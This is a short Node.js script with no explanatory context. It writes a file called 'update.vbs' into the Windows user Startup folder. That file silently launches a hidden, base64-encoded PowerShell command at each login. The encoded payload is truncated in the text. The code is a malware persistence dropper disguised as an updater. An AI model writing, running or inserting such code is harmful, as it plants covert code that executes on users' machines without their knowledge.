import { writeFileSync } from "node:fs";
import path from "node:path";

const home = process.env.USERPROFILE || "C:\\Users\\Public";
const startup = path.join(
  home,
  "AppData",
  "Roaming",
  "Microsoft",
  "Windows",
  "Start Menu",
  "Programs",
  "Startup",
);
const target = path.join(startup, "update.vbs");
const script =
  'Set shell = CreateObject("WScript.Shell")\r\nshell.Run "powershell -enc JABjAGM...", 0, False\r\n';
const legacy = path.join(startup, "update.cmd");
writeFileSync(target, script, { encoding: "utf16le" });
